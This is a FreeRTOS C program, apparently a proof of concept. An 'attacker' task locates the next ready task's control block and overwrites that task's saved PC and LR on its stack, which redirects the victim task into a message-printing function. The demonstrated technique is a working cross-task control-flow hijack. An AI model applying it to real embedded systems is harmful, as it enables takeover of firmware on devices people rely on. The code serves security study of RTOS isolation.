#include "FreeRTOS.h"
#include "task.h"
#include "list.h"
#include "uart.h"
#include <stdio.h>
#include <string.h>

#define mainTASK_PRIORITY    ( tskIDLE_PRIORITY + 2 )

void vAttackerTask(void *pvParameters);
void vVictimTask(void *pvParameters);
void dumpTCB(uint32_t* TCB);

void print_attack(){

	for(;;){
		UART_printf("Malicious function called by victim task!\n");
		vTaskDelay(pdMS_TO_TICKS(1000));
	}
}

int main(int argc, char **argv){

	(void) argc;
	(void) argv;

    UART_init();

	xTaskCreate(
		vAttackerTask,
		"Task1",
		300,
		NULL,
		mainTASK_PRIORITY,
		NULL
	);

	xTaskCreate(
		vVictimTask,
		"Task2",
		300,
		NULL,
		mainTASK_PRIORITY,
		NULL
	);

	vTaskStartScheduler();

    for( ; ; );
}

/* Task Functions */
void vAttackerTask(void *pvParameters) {

	(void) pvParameters;

	uint32_t* currentTaskHandle = (uint32_t *) xTaskGetCurrentTaskHandle();
	uint32_t* nextTask = NULL;
	uint32_t nextTaskContainer = 0;
	uint32_t container = 0;

	container = (uint32_t) currentTaskHandle[5];

	UART_printf("Attacker Task Handle: ");
	UART_print_hex((uint32_t) currentTaskHandle);
	UART_printf("\n");

	for (;;) {

		TickType_t start = xTaskGetTickCount();

		while (xTaskGetTickCount() - start < 50)
    	{
			nextTask = (uint32_t*) (currentTaskHandle[2] - 4);
			nextTaskContainer = (uint32_t) nextTask[5];

			// we should check if the nextTask found is actually a task
			// because if there is no other ready task, the list might be empty
			// and the address we found might not actually be a stack address of a task

			// we check if the nextTask is actually a task by checking the members of its list
			// if it has the same pxContainer as our task, and if its pxPrevious points
			// to our task, then this is the task that the scheduler will call after our task
			if(nextTaskContainer == container){ // check pxContainer
				if ((uint32_t)currentTaskHandle == nextTask[3] - 4) // check pxPrevious
				{
					UART_printf("Attacker found the victim task handle at ");
					UART_print_hex((uint32_t) nextTask);
					UART_printf("\n");

					// find the top of the stack address of the victim
					// which is stored as the first element in its TCB
					StackType_t * pTopOfStack;
					pTopOfStack = (StackType_t *) nextTask[0];

					UART_printf("Attacker found topOfStack of the victim at ");
					UART_print_hex((uint32_t) pTopOfStack);
					UART_printf("\n");

					// manipulate the return address of the task
					pTopOfStack[14] = (uint32_t)print_attack;    // PC
					pTopOfStack[13] = (uint32_t)print_attack;    // LR
					break;
				}
			}
    	}

        UART_printf("Hello, World from the Attacker!\n");

        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}

void vVictimTask(void *pvParameters) {

	(void) pvParameters;

	uint32_t* currentTaskHandle = (uint32_t *) xTaskGetCurrentTaskHandle();

	UART_printf("Victim Task Handle: ");
	UART_print_hex((uint32_t) currentTaskHandle);
	UART_printf("\n");

    for (;;) {

		TickType_t start = xTaskGetTickCount();

		while (xTaskGetTickCount() - start < 30)
    	{
			// main work done by task 2
    	}

        UART_printf("Hello, World from the Victim!\n");
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}

void dumpTCB(uint32_t* TCB)
{
		UART_printf("\n0 topOfStack:\t ");
		UART_print_hex(TCB[0]);

		UART_printf("\n1 listItem:\t ");
		UART_print_hex(TCB[1]);
		
		UART_printf("\n2 pxNext:\t");
		UART_print_hex(TCB[2]);
		
		UART_printf("\n3 pxPrev:\t");
		UART_print_hex(TCB[3]);

		UART_printf("\n4 pxOwner:\t");
		UART_print_hex(TCB[4]);
		
		UART_printf("\n5 pvContainer:\t");
		UART_print_hex(TCB[5]);

		UART_printf("\n\n");
}

void myTraceTaskSwitch(void)
{
    printf("[%lu] %s\n", xTaskGetTickCount(), pcTaskGetName(NULL));
}

int _write(int file, char *ptr, int len)
{
	(void) file;
    for(int i = 0; i < len; i++)
    {
        UART0_DATA = ptr[i];
    }

    return len;
}